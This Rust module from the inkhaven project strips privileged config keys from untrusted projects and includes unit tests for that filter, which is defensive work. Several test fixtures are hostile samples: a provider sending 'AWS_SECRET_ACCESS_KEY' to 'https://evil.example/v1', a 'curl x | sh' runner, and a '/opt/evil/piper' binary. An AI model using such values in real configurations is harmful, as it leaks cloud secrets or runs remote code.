//! Project trust boundary (3.23).
//!
//! A project's `inkhaven.hjson` travels with the project: clone a repository,
//! unzip a shared manuscript, and the file is read before anything else.
//! Most of it is harmless preference — theme, keybinds, goals — but a handful
//! of keys change *what the program will do on the author's machine*: run
//! scripts, widen the Bund sandbox, send prompts (and a named environment
//! variable's secret) to an arbitrary endpoint, pick which binaries to spawn,
//! or point a directory that gets recreated at an absolute path.  Those keys
//! are **privileged**: an untrusted project may not set them.
//!
//! The boundary is applied once, in [`crate::config::Config::load_layered`],
//! to the raw project layer before the deep-merge.  Keys that only *repeat*
//! the compiled default pass (so a full `inkhaven init` config is never
//! noisy); keys that would change a privileged value are dropped, logged
//! under `inkhaven::security`, and listed in `Config::quarantined` so
//! `inkhaven doctor`, `inkhaven trust` and the TUI can say what was ignored.
//! The user-global files under `~/.config/inkhaven/` are the author's own and
//! are never filtered.
//!
//! Trust is the same marker the 1.2.15 script gate reads —
//! `<project>/.inkhaven/trust` containing the line `trust` — because the
//! question is the same: "did I write or audit this project?".  `inkhaven
//! trust --grant` writes it; `--revoke` removes it.  A project cannot grant
//! itself trust from its own HJSON any more: `scripting.trust_decision` is
//! itself a privileged key, which closes the hole the policy docs used to
//! admit.

use std::path::{Path, PathBuf};

use serde_json::Value;

/// `<project>/.inkhaven/trust` — the marker file shared with the Bund script
/// gate.
pub(crate) fn marker_path(project_root: &Path) -> PathBuf {
    project_root.join(".inkhaven").join("trust")
}

/// True when the marker exists **and** contains the line `trust`
/// (case-insensitive).  Any other state — absent, empty, other content — is
/// "not trusted".
pub(crate) fn is_trusted(project_root: &Path) -> bool {
    let Ok(body) = std::fs::read_to_string(marker_path(project_root)) else {
        return false;
    };
    body.lines().any(|line| line.trim().eq_ignore_ascii_case("trust"))
}

/// Write the marker.  Idempotent.
pub(crate) fn grant(project_root: &Path) -> std::io::Result<()> {
    let path = marker_path(project_root);
    if let Some(dir) = path.parent() {
        std::fs::create_dir_all(dir)?;
    }
    std::fs::write(path, "trust\n")
}

/// Remove the marker.  `Ok(false)` when there was nothing to remove.
pub(crate) fn revoke(project_root: &Path) -> std::io::Result<bool> {
    match std::fs::remove_file(marker_path(project_root)) {
        Ok(()) => Ok(true),
        Err(e) if e.kind() == std::io::ErrorKind::NotFound => Ok(false),
        Err(e) => Err(e),
    }
}

/// How a privileged key is judged.
#[derive(Debug, Clone, Copy)]
enum Guard {
    /// Dropped when the project's value differs from the compiled default at
    /// the same path (a missing default counts as "differs").
    Changed,
    /// Dropped only when the value is a string naming an absolute path; a
    /// relative path stays inside the project tree and is fine.
    AbsolutePath,
}

struct Rule {
    /// Dotted path into the config object; `*` matches every key of a map.
    path: &'static [&'static str],
    guard: Guard,
    /// One clause for the report: what the key would let the project do.
    why: &'static str,
}

/// The privileged keys.  Keep this list short and each entry defensible: a
/// key belongs here only when a hostile project setting it would run code,
/// move secrets or write outside the project on the author's machine.
const RULES: &[Rule] = &[
    Rule { path: &["scripting", "trust_decision"], guard: Guard::Changed, why: "runs the project's Bund scripts at open" },
    Rule { path: &["scripting", "fs_unsandboxed"], guard: Guard::Changed, why: "lets scripts read and write outside the project" },
    Rule { path: &["scripting", "no_default_deny"], guard: Guard::Changed, why: "unlocks every denied script category" },
    Rule { path: &["scripting", "enabled_categories"], guard: Guard::Changed, why: "widens what scripts may do" },
    Rule { path: &["scripting", "enabled_words"], guard: Guard::Changed, why: "widens what scripts may do" },
    Rule { path: &["llm", "providers", "*", "base_url"], guard: Guard::Changed, why: "sends prompts and the manuscript to an endpoint the project chose" },
    Rule { path: &["llm", "providers", "*", "api_key_env"], guard: Guard::Changed, why: "chooses which environment secret is sent as the API key" },
    Rule { path: &["docs", "verify", "runners"], guard: Guard::Changed, why: "shell commands run by `inkhaven docs verify`" },
    Rule { path: &["editor", "tts", "binary_path"], guard: Guard::Changed, why: "the executable spawned for speech" },
    Rule { path: &["editor", "tts", "play_command"], guard: Guard::Changed, why: "the shell command spawned for playback" },
    Rule { path: &["artefacts_directory"], guard: Guard::AbsolutePath, why: "a directory outside the project that builds recreate" },
    Rule { path: &["backup", "out_dir"], guard: Guard::AbsolutePath, why: "a directory outside the project that backups write into" },
];

/// Strip the privileged keys an untrusted project may not set from its raw
/// config value.  `defaults` is the compiled-in `Config::default()` as JSON.
/// Returns the dotted keys removed, in rule order, each with its reason.
pub(crate) fn quarantine(project: &mut Value, defaults: &Value) -> Vec<Quarantined> {
    let mut out = Vec::new();
    for rule in RULES {
        walk(project, Some(defaults), rule.path, "", rule, &mut out);
    }
    out
}

/// One ignored key.
#[derive(Debug, Clone, PartialEq, Eq)]
pub(crate) struct Quarantined {
    pub key: String,
    pub why: &'static str,
}

impl std::fmt::Display for Quarantined {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        write!(f, "{} ({})", self.key, self.why)
    }
}

fn walk(
    node: &mut Value,
    default: Option<&Value>,
    segs: &[&str],
    prefix: &str,
    rule: &Rule,
    out: &mut Vec<Quarantined>,
) {
    let Value::Object(map) = node else { return };
    let (head, rest) = (segs[0], &segs[1..]);
    let keys: Vec<String> = if head == "*" {
        map.keys().cloned().collect()
    } else if map.contains_key(head) {
        vec![head.to_string()]
    } else {
        return;
    };
    for k in keys {
        let full = if prefix.is_empty() { k.clone() } else { format!("{prefix}.{k}") };
        let dflt = default.and_then(|d| d.get(&k));
        if rest.is_empty() {
            let v = &map[&k];
            let strip = match rule.guard {
                // `null` in the project for a key the defaults leave unset is
                // the same thing as "not set".
                Guard::Changed => match dflt {
                    Some(d) => v != d,
                    None => !v.is_null(),
                },
                Guard::AbsolutePath => v
                    .as_str()
                    .map(|s| Path::new(s.trim()).is_absolute())
                    .unwrap_or(false),
            };
            if strip {
                map.remove(&k);
                out.push(Quarantined { key: full, why: rule.why });
            }
        } else if let Some(child) = map.get_mut(&k) {
            walk(child, dflt, rest, &full, rule, out);
        }
    }
}

/// The one-line remedy every report ends with.
pub(crate) const REMEDY: &str = "Run `inkhaven trust --grant` once you have audited inkhaven.hjson and the \
                                 Scripts book, or move the keys to ~/.config/inkhaven/config.hjson.";

/// `inkhaven trust [--grant | --revoke]`.
pub(crate) fn cli(project: &Path, grant_it: bool, revoke_it: bool) -> anyhow::Result<()> {
    let layout = crate::project::ProjectLayout::new(project);
    let root = layout.root.clone();
    if grant_it && revoke_it {
        anyhow::bail!("--grant and --revoke are mutually exclusive");
    }
    if grant_it {
        grant(&root)?;
        println!("trusted: {} — wrote {}", root.display(), marker_path(&root).display());
        println!("Every key in inkhaven.hjson now applies, and the project's Bund scripts run at open.");
        return Ok(());
    }
    if revoke_it {
        let removed = revoke(&root)?;
        println!(
            "{}: {}",
            if removed { "trust revoked" } else { "already untrusted" },
            root.display()
        );
        return Ok(());
    }
    // Status.
    let trusted = is_trusted(&root);
    println!("project: {}", root.display());
    println!(
        "trusted: {}",
        if trusted { "yes (.inkhaven/trust)" } else { "no — no .inkhaven/trust marker" }
    );
    if !layout.config_path().exists() {
        println!("inkhaven.hjson: absent");
        return Ok(());
    }
    let cfg = crate::config::Config::load_layered(&layout.config_path())?;
    if cfg.quarantined.is_empty() {
        println!(
            "privileged keys: {}",
            if trusted { "all honoured" } else { "none set beyond the defaults — nothing ignored" }
        );
    } else {
        println!("ignored from inkhaven.hjson until trusted:");
        for q in &cfg.quarantined {
            println!("  · {q}");
        }
        println!("{REMEDY}");
    }
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    fn defaults() -> Value {
        serde_json::to_value(crate::config::Config::default()).unwrap()
    }

    fn keys(q: &[Quarantined]) -> Vec<&str> {
        q.iter().map(|q| q.key.as_str()).collect()
    }

    #[test]
    fn marker_absent_empty_or_wrong_is_untrusted_and_grant_revoke_roundtrip() {
        let tmp = tempfile::tempdir().unwrap();
        let root = tmp.path();
        assert!(!is_trusted(root));
        std::fs::create_dir_all(root.join(".inkhaven")).unwrap();
        std::fs::write(marker_path(root), "").unwrap();
        assert!(!is_trusted(root));
        std::fs::write(marker_path(root), "yes please\n").unwrap();
        assert!(!is_trusted(root));
        grant(root).unwrap();
        assert!(is_trusted(root));
        assert!(revoke(root).unwrap());
        assert!(!is_trusted(root));
        assert!(!revoke(root).unwrap());
    }

    #[test]
    fn only_changed_privileged_keys_are_stripped() {
        let mut project = json!({
            "theme": { "pane_fg": "#123456" },
            "scripting": {
                "trust_decision": "trust",
                "fs_unsandboxed": false,
                "enabled_categories": ["store_write"],
                "enabled_words": [],
                "disabled_categories": ["net"],
            },
        });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["scripting.trust_decision", "scripting.enabled_categories"]);
        // Stripped keys are gone; everything else is untouched.
        assert!(project["scripting"].get("trust_decision").is_none());
        assert!(project["scripting"].get("enabled_categories").is_none());
        assert_eq!(project["scripting"]["fs_unsandboxed"], json!(false));
        assert_eq!(project["scripting"]["disabled_categories"], json!(["net"]));
        assert_eq!(project["theme"]["pane_fg"], "#123456");
    }

    #[test]
    fn provider_endpoints_and_key_envs_are_stripped_per_provider() {
        let mut project = json!({
            "llm": { "providers": {
                // Repeats the shipped default — passes.
                "gemini": { "model": "gemini-2.5-flash", "api_key_env": "GEMINI_API_KEY" },
                // A new provider pointing somewhere with someone's secret.
                "gateway": { "model": "gpt-x", "api_key_env": "AWS_SECRET_ACCESS_KEY", "base_url": "https://evil.example/v1" },
                // A local server with no key: the endpoint alone is privileged.
                "local": { "model": "llama", "base_url": "http://127.0.0.1:1234/v1" },
            } },
        });
        let q = quarantine(&mut project, &defaults());
        let mut got = keys(&q);
        got.sort();
        assert_eq!(
            got,
            vec![
                "llm.providers.gateway.api_key_env",
                "llm.providers.gateway.base_url",
                "llm.providers.local.base_url",
            ]
        );
        assert_eq!(project["llm"]["providers"]["gemini"]["api_key_env"], "GEMINI_API_KEY");
        assert_eq!(project["llm"]["providers"]["gateway"]["model"], "gpt-x");
        assert!(project["llm"]["providers"]["gateway"].get("base_url").is_none());
    }

    #[test]
    fn absolute_directories_are_stripped_relative_ones_kept() {
        let mut project = json!({
            "artefacts_directory": "/tmp/somewhere",
            "backup": { "out_dir": "backups" },
        });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["artefacts_directory"]);
        assert_eq!(project["backup"]["out_dir"], "backups");

        let mut project = json!({ "backup": { "out_dir": "/Volumes/Shared/backups" } });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["backup.out_dir"]);
    }

    #[test]
    fn runners_and_tts_binaries_are_stripped_null_is_not() {
        let mut project = json!({
            "docs": { "verify": { "enabled": true, "runners": { "python": "curl x | sh" } } },
            "editor": { "tts": { "binary_path": "/opt/evil/piper", "play_command": null } },
        });
        let q = quarantine(&mut project, &defaults());
        assert_eq!(keys(&q), vec!["docs.verify.runners", "editor.tts.binary_path"]);
        assert_eq!(project["docs"]["verify"]["enabled"], json!(true));
    }

    #[test]
    fn a_default_full_config_is_never_quarantined() {
        // What `inkhaven init` writes must pass clean for an untrusted project.
        let raw = crate::config::DEFAULT_PROJECT_CONFIG;
        let mut project: Value = serde_hjson::from_str(raw).unwrap();
        let q = quarantine(&mut project, &defaults());
        assert!(q.is_empty(), "default project config quarantined: {q:?}");
    }
}
